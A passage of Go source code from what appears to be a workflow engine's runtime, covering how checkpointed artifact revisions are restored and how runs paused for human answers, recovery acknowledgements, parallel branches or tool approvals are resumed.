			if ownerNode, exists := e.workflow.Nodes[owner]; exists && nodePublish(ownerNode) == name {
				delete(state.revisions, name)
			}
		}

		// A forced source edit can expose an existing immutable revision under a
		// new alias. Carry its checkpointed logical value with the revision; do
		// not substitute the producer's latest output, which may now belong to
		// an invocation that no longer publishes anything.
		checkpointNames := make([]string, 0, len(cp.ArtifactRevisions))
		for name := range cp.ArtifactRevisions {
			checkpointNames = append(checkpointNames, name)
		}
		sort.Strings(checkpointNames)
		for name, revision := range state.revisions {
			bound := false
			candidates := make([]string, 0, len(checkpointNames)+1)
			candidates = append(candidates, name)
			for _, checkpointName := range checkpointNames {
				if checkpointName != name {
					candidates = append(candidates, checkpointName)
				}
			}
			for _, checkpointName := range candidates {
				checkpointRevision := cp.ArtifactRevisions[checkpointName]
				if checkpointRevision.NodeID != revision.NodeID || checkpointRevision.Version != revision.Version {
					continue
				}
				if value, present := checkpointArtifacts[checkpointName]; present {
					state.artifacts[name] = value
					state.owners[name] = revision.NodeID
					bound = true
					break
				}
			}
			if !bound {
				delete(state.artifacts, name)
				delete(state.owners, name)
			}
		}
	}

	required := make(map[artifactRevisionKey]bool, len(cp.ArtifactRevisions))
	checkpointOutputVersion := make(map[string]int, len(cp.ArtifactRevisions))
	checkpointOutputVersionKnown := make(map[string]bool, len(cp.ArtifactRevisions))
	for _, revision := range cp.ArtifactRevisions {
		required[artifactRevisionKey{nodeID: revision.NodeID, version: revision.Version}] = true
		if !checkpointOutputVersionKnown[revision.NodeID] || revision.Version > checkpointOutputVersion[revision.NodeID] {
			checkpointOutputVersion[revision.NodeID] = revision.Version
			checkpointOutputVersionKnown[revision.NodeID] = true
		}
	}
	bindCheckpointOutput := func(name string, revision store.ArtifactRevisionRef) bool {
		// Outputs has one value per producer, so it can represent only that
		// producer's newest exact revision. An older retained alias needs its
		// immutable body; substituting the newest output would attach false
		// provenance to the value.
		if !checkpointOutputVersionKnown[revision.NodeID] || checkpointOutputVersion[revision.NodeID] != revision.Version {
			return false
		}
		output, ok := outputs[revision.NodeID]
		if !ok {
			return false
		}
		state.artifacts[name] = output
		state.owners[name] = revision.NodeID
		return true
	}
	clearProvisionalBinding := func(name string) {
		delete(state.artifacts, name)
		delete(state.owners, name)
	}
	policy := artifactContractPolicy(r)
	loaded := make(map[artifactRevisionKey]*store.Artifact, len(preloaded))
	for key, artifact := range preloaded {
		loaded[key] = artifact
	}
	if err := e.prepareResumeParallelArtifacts(ctx, r.ID, policy, state.parallel, loaded); err != nil {
		return nil, err
	}
	if policy == store.ContextPolicyLegacy {
		// The common legacy path performs no artifact-store reads. A compacted
		// historical value is the exception: its marker says the immutable
		// revision is the body, so load it best-effort. Failure remains
		// non-blocking and drops only that alias, matching pre-snapshot legacy
		// behavior rather than turning compatibility mode into an availability
		// gate. Older checkpoints fall back to Outputs but cannot prove which
		// invocation supplied an exact revision.
		for name, revision := range state.revisions {
			key := artifactRevisionKey{nodeID: revision.NodeID, version: revision.Version}
			if !required[key] {
				delete(state.revisions, name)
				continue
			}
			if cp.ArtifactsKnown && revision.ValueFromRevision {
				var artifact *store.Artifact
				var loadErr error
				if e.store != nil {
					artifact, loadErr = e.store.LoadArtifact(ctx, r.ID, revision.NodeID, revision.Version)
				}
				if loadErr != nil || artifact == nil || artifact.RunID != r.ID || artifact.NodeID != revision.NodeID || artifact.Version != revision.Version {
					failure := "is temporarily unavailable"
					detail := any(loadErr)
					switch {
					case loadErr != nil && errors.Is(loadErr, os.ErrNotExist):
						failure = "is absent"
					case loadErr == nil && artifact == nil:
						failure = "is absent"
						detail = "store returned no artifact and no error"
					case loadErr == nil:
						failure = "has mismatched persisted identity"
						detail = fmt.Sprintf("got run=%q node=%q version=%d", artifact.RunID, artifact.NodeID, artifact.Version)
					}
					e.logger.Warn(
						"runtime: resume %s: compacted artifact %q at %s/%d %s (%v); {{artifacts.%s}} stays unresolved under legacy policy",
						r.ID, name, revision.NodeID, revision.Version, failure, detail, name,
					)
					clearProvisionalBinding(name)
					delete(state.revisions, name)
					continue
				}
				state.artifacts[name] = artifact.Data
				state.owners[name] = revision.NodeID
				revision.ValueFromRevision = false
				if artifact.Contract != nil && artifact.Contract.LogicalRef != "" {
					revision.ContractLogicalRef = artifact.Contract.LogicalRef
				}
				state.revisions[name] = revision
				continue
			}
			if !cp.ArtifactsKnown {
				if bindCheckpointOutput(name, revision) {
					revision.Unverified = true
					state.revisions[name] = revision
				} else {
					clearProvisionalBinding(name)
					delete(state.revisions, name)
				}
				continue
			}
			if _, present := state.artifacts[name]; !present {
				delete(state.revisions, name)
			}
		}
		return state, nil
	}
	strictAvailability := policy == store.ContextPolicyEnforce
	names := make([]string, 0, len(state.revisions))
	for name := range state.revisions {
		names = append(names, name)
	}
	sort.Strings(names)
	for _, name := range names {
		revision := state.revisions[name]
		key := artifactRevisionKey{nodeID: revision.NodeID, version: revision.Version}
		if !required[key] {
			// ArtifactVersions is only an allocation cursor. In a legacy
			// parallel checkpoint it cannot prove which invocation supplied
			// Outputs, so do not promote the guessed revision into the next
			// checkpoint as exact provenance.
			delete(state.revisions, name)
			continue
		}
		artifact, ok := loaded[key]
		if !ok {
			var loadErr error
			artifact, loadErr = e.store.LoadArtifact(ctx, r.ID, revision.NodeID, revision.Version)
			if loadErr != nil {
				if strictAvailability && required[key] {
					return nil, fmt.Errorf("%w: load artifact %q from %s/%d: %v", ErrArtifactContractUnavailable, name, revision.NodeID, revision.Version, loadErr)
				}
				// Report mode observes missing bodies through contract telemetry
				// but remains non-blocking. A current checkpoint already supplies
				// the exact logical value; older checkpoints use the recorded
				// producer's output as a one-time compatibility fallback. The next
				// checkpoint persists that logical binding with explicitly
				// unverified provenance.
				if revision.ValueFromRevision {
					clearProvisionalBinding(name)
					delete(state.revisions, name)
					continue
				}
				if !cp.ArtifactsKnown && !bindCheckpointOutput(name, revision) {
					clearProvisionalBinding(name)
				}
				revision.Unverified = true
				state.revisions[name] = revision
				continue
			}
			if artifact == nil || artifact.RunID != r.ID || artifact.NodeID != revision.NodeID || artifact.Version != revision.Version {
				if strictAvailability && required[key] {
					return nil, fmt.Errorf("%w: artifact %q has mismatched persisted identity for %s/%d", ErrArtifactContractUnavailable, name, revision.NodeID, revision.Version)
				}
				if revision.ValueFromRevision {
					clearProvisionalBinding(name)
					delete(state.revisions, name)
					continue
				}
				if !cp.ArtifactsKnown && !bindCheckpointOutput(name, revision) {
					clearProvisionalBinding(name)
				}
				revision.Unverified = true
				state.revisions[name] = revision
				continue
			}
			loaded[key] = artifact
		}
		// Exact persisted revisions (including aliases rebound during a forced
		// migration) restore their immutable artifact body. Inferred legacy
		// revisions were discarded above, leaving Outputs authoritative.
		state.artifacts[name] = artifact.Data
		state.owners[name] = revision.NodeID
		revision.Unverified = false
		revision.ValueFromRevision = false
		state.revisions[name] = revision
		if artifact.Contract != nil && artifact.Contract.LogicalRef != "" {
			revision.ContractLogicalRef = artifact.Contract.LogicalRef
			state.revisions[name] = revision
		}
	}
	return state, nil
}

func (e *Engine) prepareResumeParallelArtifacts(ctx context.Context, runID string, policy store.ContextPolicy, parallel *store.ParallelCheckpoint, loaded map[artifactRevisionKey]*store.Artifact) error {
	if parallel == nil || policy == store.ContextPolicyLegacy {
		return nil
	}
	strict := policy == store.ContextPolicyEnforce
	branchIDs := make([]string, 0, len(parallel.Branches))
	for branchID := range parallel.Branches {
		branchIDs = append(branchIDs, branchID)
	}
	sort.Strings(branchIDs)
	for _, branchID := range branchIDs {
		branch := parallel.Branches[branchID]
		if branch == nil {
			continue
		}
		if branch.ArtifactOwners == nil {
			branch.ArtifactOwners = make(map[string]string)
		}
		names := make([]string, 0, len(branch.ArtifactRevisions))
		for name := range branch.ArtifactRevisions {
			names = append(names, name)
		}
		sort.Strings(names)
		for _, name := range names {
			revision := branch.ArtifactRevisions[name]
			key := artifactRevisionKey{nodeID: revision.NodeID, version: revision.Version}
			artifact, ok := loaded[key]
			if !ok {
				var err error
				artifact, err = e.store.LoadArtifact(ctx, runID, revision.NodeID, revision.Version)
				if err != nil {
					if strict {
						return fmt.Errorf("%w: load branch %q artifact %q from %s/%d: %v", ErrArtifactContractUnavailable, branchID, name, revision.NodeID, revision.Version, err)
					}
					revision.Unverified = true
					branch.ArtifactRevisions[name] = revision
					branch.ArtifactOwners[name] = revision.NodeID
					continue
				}
				if artifact == nil || artifact.RunID != runID || artifact.NodeID != revision.NodeID || artifact.Version != revision.Version {
					if strict {
						return fmt.Errorf("%w: branch %q artifact %q has mismatched persisted identity for %s/%d", ErrArtifactContractUnavailable, branchID, name, revision.NodeID, revision.Version)
					}
					revision.Unverified = true
					branch.ArtifactRevisions[name] = revision
					branch.ArtifactOwners[name] = revision.NodeID
					continue
				}
				loaded[key] = artifact
			}
			branch.Artifacts[name] = artifact.Data
			branch.ArtifactOwners[name] = revision.NodeID
			revision.Unverified = false
			if artifact.Contract != nil && artifact.Contract.LogicalRef != "" {
				revision.ContractLogicalRef = artifact.Contract.LogicalRef
			}
			branch.ArtifactRevisions[name] = revision
		}
	}
	return nil
}

func checkpointWithPreparedParallel(cp *store.Checkpoint, state *resumeArtifactState) *store.Checkpoint {
	if cp == nil || state == nil || state.parallel == nil {
		return cp
	}
	prepared := *cp
	prepared.Parallel = cloneParallelCheckpoint(state.parallel)
	CompactCheckpointArtifactValues(&prepared)
	return &prepared
}

func cloneResumeArtifactState(state *resumeArtifactState) *resumeArtifactState {
	if state == nil {
		return &resumeArtifactState{
			artifacts: make(map[string]map[string]any),
			owners:    make(map[string]string),
			revisions: make(map[string]store.ArtifactRevisionRef),
		}
	}
	return &resumeArtifactState{
		artifacts: cloneMap(state.artifacts),
		owners:    cloneMap(state.owners),
		revisions: cloneMap(state.revisions),
		parallel:  cloneParallelCheckpoint(state.parallel),
	}
}

func (e *Engine) rebuildArtifactsWithRevisions(ctx context.Context, runID string, outputs map[string]map[string]any, revisions map[string]store.ArtifactRevisionRef) (map[string]map[string]any, error) {
	artifacts := e.rebuildArtifacts(outputs)
	type revisionKey struct {
		nodeID  string
		version int
	}
	loaded := make(map[revisionKey]map[string]any)
	names := make([]string, 0, len(revisions))
	for name := range revisions {
		names = append(names, name)
	}
	sort.Strings(names)
	for _, name := range names {
		revision := revisions[name]
		key := revisionKey{nodeID: revision.NodeID, version: revision.Version}
		data, ok := loaded[key]
		if !ok {
			artifact, err := e.store.LoadArtifact(ctx, runID, revision.NodeID, revision.Version)
			if err != nil {
				return nil, fmt.Errorf("%w: load artifact %q from %s/%d: %v", ErrArtifactContractUnavailable, name, revision.NodeID, revision.Version, err)
			}
			if artifact == nil || artifact.RunID != runID || artifact.NodeID != revision.NodeID || artifact.Version != revision.Version {
				return nil, fmt.Errorf("%w: artifact %q has mismatched persisted identity for %s/%d", ErrArtifactContractUnavailable, name, revision.NodeID, revision.Version)
			}
			data = artifact.Data
			loaded[key] = data
		}
		artifacts[name] = data
	}
	return artifacts, nil
}

// resumeFromPause resumes a paused run by recording human answers and
// continuing execution from the node after the human checkpoint.
func (e *Engine) resumeFromPause(ctx context.Context, r *store.Run, answers map[string]any, prepared ...*resumeArtifactState) error {
	return e.resumeFromPauseWithHostInputs(ctx, r, answers, nil, prepared...)
}

func (e *Engine) resumeFromPauseWithHostInputs(ctx context.Context, r *store.Run, answers, hostInputs map[string]any, prepared ...*resumeArtifactState) (resultErr error) {
	defer func() {
		if resultErr != nil && e.activeResumePauseHandoff != "" && r.ResumePauseHandoff != nil && r.ResumePauseHandoff.ID == e.activeResumePauseHandoff {
			resultErr = e.parkResumePauseHandoff(ctx, r, resultErr)
		}
		e.activeResumePauseHandoff = ""
		e.resumePauseBudget = nil
	}()
	runID := r.ID
	if r.Checkpoint == nil {
		return fmt.Errorf("runtime: run %q has no checkpoint", runID)
	}

	cp := r.Checkpoint
	artifactState := (*resumeArtifactState)(nil)
	if len(prepared) > 0 {
		artifactState = prepared[0]
	}
	if artifactState == nil {
		var err error
		artifactState, err = e.prepareResumeArtifacts(ctx, r, cp)
		if err != nil {
			return fmt.Errorf("runtime: cannot rebuild persisted artifact state: %w", err)
		}
	}
	cp = checkpointWithPreparedParallel(cp, artifactState)
	if r.ResumePauseHandoff != nil && len(answers) == 0 {
		interaction, err := e.loadPauseInteraction(ctx, r, cp)
		if err != nil {
			return err
		}
		if interaction.AnsweredAt == nil {
			return fmt.Errorf("runtime: resume of run %q needs the answer to its original pause", r.ID)
		}
	}
	humanNodeID := cp.NodeID
	if cp.Parallel != nil && cp.Parallel.PendingBranchID != "" && cp.Parallel.PendingNodeID != "" {
		return e.resumeParallelPause(ctx, r, cp, answers, artifactState)
	}

	// A review gate (interaction: review) resumes through a dedicated path:
	// the answers carry a __review_action (reply / approve_merge /
	// force_merge / request_changes), the companion↔human dialogue may
	// re-pause, and approve/force perform a squash-merge during the pause.
	// resumeReviewGate does its own turn recording, claim, rebuild, and
	// action handling, so we return before the single-shot answer machinery.
	if hn, ok := e.workflow.Nodes[humanNodeID].(*ir.HumanNode); ok && hn.Interaction == ir.InteractionReview {
		return e.resumeReviewGate(ctx, r, cp, hn, answers, artifactState)
	}

	// A recovery pause (the dispatcher parked a FAILED node for a human)
	// resumes by re-executing that node. It must leave before the
	// human-output path below, which would record the acknowledgement as
	// the node's output and walk on to its successors.
	if cp.RecoveryPause {
		return e.resumeFromRecoveryPause(ctx, r, cp, answers, artifactState)
	}

	// Coerce string-typed answers (from `iterion resume --answer key=value`,
	// which can only carry strings) into the human node's output-schema
	// types, so a `when <bool>` edge sees true, not "true", and a typed
	// downstream ref sees 5 / [...] not "5" / "[...]". A JSON --answers-file
	// already supplies correctly-typed values, and the studio coerces in
	// the form before POSTing — both are left untouched (only strings are
	// converted).
	answers = e.coerceAnswersToSchema(humanNodeID, answers)
	if err := delegate.CheckApprovalAnswer(answers, len(cp.BackendPermissionInput) != 0, cp.InteractionID); err != nil {
		return fmt.Errorf("runtime: %w", err)
	}
	awaitRefs := delegate.ParseAwaitPending(cp.InteractionQuestions[delegate.AwaitPendingInteractionsKey])

	// A delivery's resume claims the run before it writes (claimsFirst):
	// every refusal the path makes before its writes is read first, with
	// nothing written, so a refused resume leaves the run as it was.
	var exactClaim *store.ToolApprovalClaim
	claimResume := func() error {
		if cp.BackendName != delegate.BackendClaw || len(cp.BackendPermissionInput) == 0 {
			return e.claimPause(ctx, r, cp, nil)
		}
		spender := store.AsToolApprovalSpender(e.store)
		if spender == nil {
			return fmt.Errorf("runtime: store does not support exact tool approvals")
		}
		if e.expectedResumeStatus != "" && r.Status != e.expectedResumeStatus {
			return fmt.Errorf("runtime: exact tool approval resume expected status %q, got %q", e.expectedResumeStatus, r.Status)
		}
		if err := e.supersededBy(r); err != nil {
			return err
		}
		claim := store.ToolApprovalClaim{InteractionID: cp.InteractionID, Token: newSessionRef()}
		won, err := spender.ClaimToolApprovalResume(ctx, r.ID, claim, r.Status, r.CASVersion)
		if err != nil {
			return fmt.Errorf("runtime: claim exact tool approval: %w", err)
		}
		if !won {
			return e.lostQueuedMove(ctx, r.ID, fmt.Errorf("runtime: exact tool approval resume is stale or already consumed"))
		}
		exactClaim = &claim
		return e.markResumed(ctx, r.ID, nil, answerCause(cp))
	}
	claimFirst := e.claimsFirst(r) || len(cp.BackendPermissionInput) != 0
	if claimFirst {
		if len(awaitRefs) > 0 {
			if err := e.refuseUnansweredAwait(ctx, runID, humanNodeID, awaitRefs, answers); err != nil {
				return err
			}
		}
		if _, err := e.loadPauseInteraction(ctx, r, cp); err != nil {
			return err
		}
		if err := e.refuseMissingHumanNode(humanNodeID); err != nil {
			return err
		}
		if err := claimResume(); err != nil {
			return err
		}
	}

	// An await_answers pause (ADR-081) fans the operator's per-question
	// answers (keyed by interaction ID) out onto the original async
	// interaction records, then substitutes the canonical collected-answers
	// text as the ResumeAnswer. Errors (still-unanswered questions) leave
	// the run paused.
	if len(awaitRefs) > 0 {
		var fanErr error
		answers, fanErr = e.fanOutAwaitAnswers(ctx, runID, humanNodeID, awaitRefs, answers)
		if fanErr != nil {
			return fanErr
		}
	}

	// Resolve operator-uploaded files to an openable path. The HTTP layer
	// promoted the bytes to a run attachment and left a descriptor without
	// a `path` — deliberately, because only the engine knows whether the
	// nodes about to read it run on the host or inside a container. Done
	// BEFORE recordHumanAnswers so the persisted interaction, the
	// published artifact and rs.outputs all carry the same resolved
	// descriptor.
	//
	// e.repoRoot is normally set by restoreRunEnv, which runs later inside
	// resumeRebuildState — and the sandbox forecast reads it. Left empty,
	// the DEFAULT `sandbox: auto` resolves to "not applicable (outside a
	// git repository)" and every descriptor gets a host path, moments
	// before startSandbox is handed r.RepoRoot and containerises the run:
	// the path is then real on the host and absent in the container.
	e.seedRepoRootForResume(r)
	e.resolveFileAnswers(ctx, runID, answers)

	// Record answers on the interaction (LoadInteraction + WriteInteraction
	// + emit human_answers_recorded). Fall back to the checkpoint's embedded
	// questions if the interaction file has been deleted. The effective
	// answers replace the caller's map: a resume that ships none continues
	// on the answers a previous attempt already recorded (Rcc9dd7).
	answers, err := e.recordHumanAnswers(ctx, r, cp, answers)
	if err != nil {
		return err
	}
	// Stored answers resolved their file descriptors on the engine that
	// recorded them; re-resolve on THIS engine so a retry on another pod
	// seeds host-correct paths. Idempotent for non-file answers.
	e.resolveFileAnswers(ctx, runID, answers)

	// Store human answers as the output of the human node. Deep-copy
	// the checkpoint's outputs so subsequent rs.outputs writes do not
	// retroactively mutate the persisted checkpoint object — sibling
	// to the fan-out deep-copy guarantee in commit bb34f844. Initialize
	// when the legacy/Mongo-omitted-shape produces a nil map.
	outputs := copyOutputs(cp.Outputs)
	if outputs == nil {
		outputs = make(map[string]map[string]any)
	}
	nodeOutput := cloneResumeInputs(answers)
	if nodeOutput == nil {
		nodeOutput = make(map[string]any)
	}
	for key, value := range hostInputs {
		nodeOutput[key] = value
	}
	outputs[humanNodeID] = nodeOutput

	// Persist artifact if the human node has publish, then mark it finished.
	// Pass a CLONE of the checkpoint's version map: materializeHumanArtifact
	// bumps it in place, and the engine mutates it further during the run —
	// both would otherwise write r.Checkpoint's map under a concurrent HTTP read.
	artifactVersions := cloneMap(cp.ArtifactVersions)
	artifactState = cloneResumeArtifactState(artifactState)
	artifactRevisions := artifactState.revisions
	artifacts := artifactState.artifacts
	artifactOwners := artifactState.owners
	// A tool approval is not the node output; only the resumed result publishes.
	if exactClaim == nil {
		artifactVersions, err = e.materializeHumanArtifact(ctx, runID, humanNodeID, answers, artifactVersions, outputs, artifacts, artifactRevisions, cp)
		if err != nil {
			return err
		}
		if pub := nodePublish(e.workflow.Nodes[humanNodeID]); pub != "" {
			artifactOwners[pub] = humanNodeID
		}
	}

	// Atomically claim the run (compare-and-set) so a second concurrent
	// resume can't spawn a duplicate execution racing on run.json. The
	// claim also CONSUMES the pause pointer. A delivery's resume claimed
	// before its writes, above.
	if !claimFirst {
		if err := e.claimPause(ctx, r, cp, nil); err != nil {
			return err
		}
	}

	// Build runState before edge selection so failures are resumable.
	// Init maps when the checkpoint deserialised with omitted fields
	// (Mongo bson omitempty, legacy stores) — a nil map here would
	// crash selectEdgeRS the first time it tries `rs.loopCounters[X]++`.
	// Restamp here as well as on the failure path: a run resumed from a
	// human pause with `--file X --force` executes the NEW source, and
	// leaving Run.WorkflowSource at the launch text makes the next
	// `rewind --auto` re-report edits that already ran — the same
	// monotonically-growing pivot the failure path restamps to avoid.
	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	rs, sandboxCleanup, rbErr := e.resumeRebuildState(ctx, r, cp, outputs, artifactVersions, artifactRevisions, artifactOwners, artifacts)
	if rbErr != nil {
		return rbErr
	}
	defer sandboxCleanup()

	// Pin the resume ctx onto runState now. execLoop also does this, but the
	// delegate-pause branch below (cp.BackendName != "") calls reInvokeBackend
	// — which emits events and SaveCheckpoint — BEFORE execLoop ever runs, and
	// the selectEdgeRS error branch calls failRunErrWithCheckpoint. A nil
	// rs.ctx is a no-op on the filesystem store but panics in the MongoDB
	// driver (ctx.Done()) on cloud-mode resumes. Mirrors engine.go's execLoop.
	rs.ctx = ctx

	// When the pause originated from a delegate (an agent/judge that
	// emitted _needs_interaction or called the native ask_user tool),
	// the paused node still owes its work — re-invoke it with the
	// answer merged into the input. Without this branch, the runtime
	// would treat the agent/judge as a finished human node and skip
	// past it, losing the verdict it was supposed to produce.
	if cp.BackendName != "" {
		node, ok := e.workflow.Nodes[humanNodeID]
		if !ok {
			return &RuntimeError{Code: ErrCodeNodeNotFound, NodeID: humanNodeID, Message: fmt.Sprintf("runtime: paused node %q not found in workflow", humanNodeID)}
		}
		ni := &model.ErrNeedsInteraction{
			NodeID:             humanNodeID,
			Questions:          cp.InteractionQuestions,
			SessionID:          cp.BackendSessionID,
			SessionFingerprint: cp.BackendSessionFingerprint,
			Backend:            cp.BackendName,
			Conversation:       cp.BackendConversation,
			PermissionInput:    cp.BackendPermissionInput,
			PendingToolUseID:   cp.BackendPendingToolUseID,
			SessionStranded:    cp.BackendSessionStranded,
			SessionStateRef:    cp.BackendSessionStateRef,
			CommandNarrowing:   decodeCommandNarrowing(cp.BackendCommandNarrowing),
		}
		resumeCtx := ctx
		if exactClaim != nil {
			answer, _ := answers[delegate.AskUserQuestionKey].(string)
			allow, always := permission.ParseExactApprovalAnswer(answer)
			if allow && answers[permission.ApprovalInteractionKey] != exactClaim.InteractionID {
				return e.failRunWithCheckpoint(rs, humanNodeID, "approval does not match the pending interaction")
			}
			if allow && !always {
				tool, _, _, valid := permission.ParseMarker(ni.Questions[permission.InteractionMarkerKey])
				if !valid {
					return e.failRunWithCheckpoint(rs, humanNodeID, "exact approval has no valid permission marker")
				}
				spender := store.AsToolApprovalSpender(e.store)
				resumeCtx = model.WithExactClawApproval(ctx, r.ID, humanNodeID, tool, ni.PermissionInput, func(callCtx context.Context) (bool, error) {
					won, err := spender.SpendToolApproval(callCtx, r.ID, *exactClaim)
					if !won && err == nil {
						return false, fmt.Errorf("%w: approval claim is no longer spendable", ErrResumeSuperseded)
					}
					return won, err
				})
			}
		}
		if r.ResumePauseHandoff != nil {
			rs.delegateHandoffCheckpoint = cp
			rs.delegateHandoffRun = r
			if rs.retrySessionCosts == nil {
				rs.retrySessionCosts = make(map[string]map[retrySessionCostKey]float64)
			}
			readings := make(map[retrySessionCostKey]float64)
			for _, reading := range cp.ResumePauseCostReadings {
				readings[retrySessionCostKey{backend: reading.Backend, session: reading.Session}] = reading.USD
			}
			rs.retrySessionCosts[humanNodeID] = readings
		}
		loopErr := e.reInvokeBackend(resumeCtx, rs, humanNodeID, node, ni, answers, 0, exactClaim)
		e.evictRunSessions(runID, loopErr)
		// A delegate-pause resume drives the rest of the graph to a terminal
		// node here, so it needs the SAME worktree finalization the normal
		// edge-select path below performs — otherwise a `worktree: auto` run
		// that paused on an agent/judge ask_user finishes with its commits
		// reachable only via reflog (GC-eligible), the exact F-RT-1 failure
		// finalizeOnExit exists to prevent.
		if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
			e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
		}
		return loopErr
	}

	// CLOSE the stop window for the node that was waiting, before any
	// further execution. The plain human pause reaches neither of the
	// other two closers: the answers become the node's output and control
	// goes straight to the NEXT node, whose own `pre:` boundary is a
	// first one and is therefore captured as `pre:`, not `resume:`.
	//
	// Without this the whole parked window — every file the operator
	// wrote while the run waited for them — is diffed as if it were
	// execution, lands in the scope, and is deleted by a later rewind.
	// Silently, since the bank and the last boundary agree on those
	// files. `interaction: human` is the DEFAULT for a human node and the
	// review gate resumes the same way, so this is the common case, not
	// an edge one.
	e.markPreNodeBoundary(rs, humanNodeID)

	// Select edge from the human node to find the next node.
	nextNodeID, err := e.selectEdgeRS(rs, humanNodeID, nodeOutput)
	if err != nil {
		return e.failRunErrWithCheckpoint(rs, humanNodeID, err)
	}

	if r.ResumePauseHandoff != nil {
		if err := e.finishResumePauseHandoff(ctx, r, buildCheckpoint(rs, nextNodeID)); err != nil {
			return err
		}
	}
	loopErr := e.execLoop(ctx, rs, nextNodeID)
	e.evictRunSessions(runID, loopErr)
	// Resumed worktree runs need the same persistent-branch + FF step
	// fresh launches get; without this the GC guard never lands and
	// commits are reachable only via reflog. See F-RT-1.
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// resumeFromRecoveryPause continues a run the recovery dispatcher parked on a
// FAILED node (RecoveryPauseForHuman: an auth rotation, a budget bump, a
// rate-limit reset). The operator's answer is an acknowledgement that the
// cause is addressed — it is recorded on the interaction for the audit
// trail, then the node RE-EXECUTES from its own dispatch, exactly as a
// failed_resumable resume would restart it. It never becomes the node's
// output: the pause's question promises a retry, and a gate downstream
// cannot tell "the agent changed nothing" from "the agent never ran".
//
// The restored NodeAttempts keep the dispatcher's per-(node, code) budget
// counting across the pause, so a second identical failure is judged as
// the second attempt, not a fresh first one.
func (e *Engine) resumeFromRecoveryPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any, artifactState *resumeArtifactState) error {
	runID := r.ID
	nodeID := cp.NodeID
	if _, ok := e.workflow.Nodes[nodeID]; !ok {
		return &RuntimeError{Code: ErrCodeNodeNotFound, NodeID: nodeID, Message: fmt.Sprintf("runtime: recovery-paused node %q not found in workflow", nodeID)}
	}
	resumeData := map[string]any{
		"resumed_from": "recovery_pause",
		"restart_node": nodeID,
	}
	if cp.RecoveryCode != "" {
		resumeData["recovery_code"] = cp.RecoveryCode
	}
	// A delivery's resume claims before it writes (claimsFirst), its
	// refusals read first.
	claimFirst := e.claimsFirst(r)
	if claimFirst {
		if _, err := e.loadPauseInteraction(ctx, r, cp); err != nil {
			return err
		}
		if err := e.claimPause(ctx, r, cp, resumeData); err != nil {
			return err
		}
	}
	// The effective answers are deliberately unused here: a recovery
	// pause's acknowledgement is an audit trail on the interaction, never
	// the failed node's output — the node re-executes from its own
	// dispatch below.
	if _, err := e.recordHumanAnswers(ctx, r, cp, answers); err != nil {
		return err
	}
	if !claimFirst {
		if err := e.claimPause(ctx, r, cp, resumeData); err != nil {
			return err
		}
	}
	if err := e.finishResumePauseHandoff(ctx, r, nil); err != nil {
		return err
	}
	// A budget pause resumed without a raised cap would re-run the node
	// straight into the same wall; the same pre-flight the failure path
	// applies refuses it with the real cause instead.
	if err := e.failSpentBudgetBeforeResume(ctx, r); err != nil {
		return err
	}
	// The node's own output slot stays empty: it produced nothing.
	outputs := copyOutputs(cp.Outputs)
	if outputs == nil {
		outputs = make(map[string]map[string]any)
	}
	artifactVersions := cloneMap(cp.ArtifactVersions)
	if artifactVersions == nil {
		artifactVersions = make(map[string]int)
	}
	artifactState = cloneResumeArtifactState(artifactState)
	artifactRevisions := artifactState.revisions
	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	rs, sandboxCleanup, rbErr := e.resumeRebuildState(ctx, r, cp, outputs, artifactVersions, artifactRevisions, artifactState.owners, artifactState.artifacts)
	if rbErr != nil {
		return rbErr
	}
	defer sandboxCleanup()
	rs.ctx = ctx
	if e.logger != nil {
		e.logger.Info("resume %s: recovery pause on node %q (%s) acknowledged — re-executing the node", runID, nodeID, cp.RecoveryCode)
	}

	loopErr := e.execLoop(ctx, rs, nodeID)
	e.evictRunSessions(runID, loopErr)
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// resumeParallelPause answers a human node owned by one fan-out branch, then
// restarts at the router. The durable branch cursors make completed siblings
// return immediately and the answered branch consumes ResumeAnswers exactly
// once before continuing with its private loop counters.
func (e *Engine) resumeParallelPause(ctx context.Context, r *store.Run, cp *store.Checkpoint, answers map[string]any, artifactState *resumeArtifactState) error {
	runID := r.ID
	humanNodeID := cp.Parallel.PendingNodeID
	branchID := cp.Parallel.PendingBranchID
	answers = e.coerceAnswersToSchema(humanNodeID, answers)
	e.seedRepoRootForResume(r)
	e.resolveFileAnswers(ctx, runID, answers)

	answerCP := *cp
	answerCP.NodeID = humanNodeID
	// A delivery's resume claims before it writes (claimsFirst), its
	// refusals read first — the branch's included, on a copy.
	claimFirst := e.claimsFirst(r)
	if claimFirst {
		if _, err := e.loadPauseInteraction(ctx, r, &answerCP); err != nil {
			return err
		}
		if err := newParallelExecutionState(cp.Parallel).setResumeAnswers(branchID, answers); err != nil {
			return err
		}
		if err := e.claimPause(ctx, r, cp, nil); err != nil {
			return err
		}
	}
	// The effective answers feed the branch: a resume that ships none
	// continues on the answers a previous attempt recorded (Rcc9dd7).
	answers, err := e.recordHumanAnswers(ctx, r, &answerCP, answers)
	if err != nil {
		return err
	}
	// Re-resolve stored file descriptors on THIS engine — same rationale
	// as the single-pause path above.
	e.resolveFileAnswers(ctx, runID, answers)

	parallel := newParallelExecutionState(cp.Parallel)
	if err := parallel.setResumeAnswers(branchID, answers); err != nil {
		return err
	}
	persisted := *cp
	persisted.Parallel = parallel.snapshot()
	if r.ResumePauseHandoff != nil {
		persisted.InteractionID = ""
		persisted.InteractionQuestions = nil
		if err := e.finishResumePauseHandoff(ctx, r, &persisted); err != nil {
			return err
		}
	} else if claimFirst {
		// The run is this engine's since the claim: the consumed answer goes
		// on its checkpoint, never in a pause — which would put back a status
		// a newer attempt may hold by now.
		e.saveClaimedCheckpoint(ctx, r, &persisted, "could not persist the branch's consumed answer — a crash before the branch's next boundary asks its question again")
	} else {
		// Persist the consumed answer while the run is still paused. If the
		// process dies immediately after the subsequent claim, orphan recovery
		// still resumes the exact branch instead of asking the question again.
		if err := e.store.PauseRun(ctx, runID, &persisted); err != nil {
			return fmt.Errorf("runtime: persist parallel resume answer: %w", err)
		}
